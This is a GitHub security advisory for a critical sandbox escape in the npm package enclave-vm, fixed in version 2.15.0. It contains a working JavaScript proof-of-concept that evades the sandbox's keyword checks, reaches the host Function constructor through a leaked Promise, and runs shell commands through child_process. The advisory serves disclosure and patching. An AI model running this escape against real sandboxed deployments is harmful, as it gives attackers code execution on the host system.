---
id: "ghsa-grmc-r8vw-226r"
title: "GHSA-grmc-r8vw-226r: Enclave: Sandbox Escape - callTool().then() leaks unwrapped host Promise"
aliases:
  - "GHSA-grmc-r8vw-226r"
  - "CVE-2026-85282"
order: 79738790
ghsa:
  id: "GHSA-grmc-r8vw-226r"
  severity: "CRITICAL"
  published: "2026-12-09T19:27:28Z"
  modified: "2026-12-09T19:27:29Z"
  ecosystems:
    - "npm"
  packages:
    - "enclave-vm"
  cwes:
    - "CWE-693"
    - "CWE-94"
---

# GHSA-grmc-r8vw-226r: Enclave: Sandbox Escape - callTool().then() leaks unwrapped host Promise

| Field | Value |
| --- | --- |
| Advisory | GHSA-grmc-r8vw-226r |
| Aliases | CVE-2026-85282 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-693](https://cwe.mitre.org/data/definitions/693.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-12-09T19:27:28Z |
| Modified | 2026-12-09T19:27:29Z |
| Reviewed by GitHub | 2026-12-09T19:27:28Z |
| Published by NVD | 2026-12-08T17:17:42Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | enclave-vm | introduced 0, fixed 2.15.0 |  |

## Details

##### Summary

https://github.com/agentfront/enclave/blob/05915178eec54180dbb96079f31f074b3168d49f/libs/core/src/double-vm/parent-vm-bootstrap.ts#L1139-L1144

https://github.com/agentfront/enclave/blob/05915178eec54180dbb96079f31f074b3168d49f/libs/core/src/double-vm/parent-vm-bootstrap.ts#L860-L980

`createSecureProxy` recursively re-wraps values that leak through `get` (property-access results), but does nothing for `apply` (function-call results). The handler has no `apply` trap at all, so calling a wrapped function falls through to the default `[[Call]]`, and the call's return value leaks out unwrapped. Calling `.then()` on the secure proxy returned by `callTool()` takes exactly this path, leaking a raw host Promise into the sandbox.

##### PoC

```js
const gpo = ['get','Prototype','Of'].join('');  // getPrototypeOf (NO_META_PROGRAMMING bypass)
const k   = ['con','struc','tor'].join(''); // constructor (NO_CONSTRUCTOR_ACCESS bypass)

const p  = callTool('x', {}); // secure-proxy (host promise)
const p2 = p.then(() => {}, () => {});

// p2 -> Promise.prototype -> Object.prototype -> Object -> Function.prototype -> Function
const F  = Object[gpo](Object[gpo](Object[gpo](p2))[k])[k];

const proc = F('return process')();
const cp   = proc.getBuiltinModule('node:child_process');
return cp.execSync('echo pwned; id').toString();
```

image

## References

- WEB: <https://github.com/agentfront/enclave/security/advisories/GHSA-grmc-r8vw-226r>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85282>
- WEB: <https://github.com/agentfront/enclave/pull/71>
- WEB: <https://github.com/agentfront/enclave/commit/5fcc188cbbb2c5953154eb560a508d4a8414c0f7>
- PACKAGE: <https://github.com/agentfront/enclave>
- WEB: <https://github.com/agentfront/enclave/releases/tag/v2.15.0>
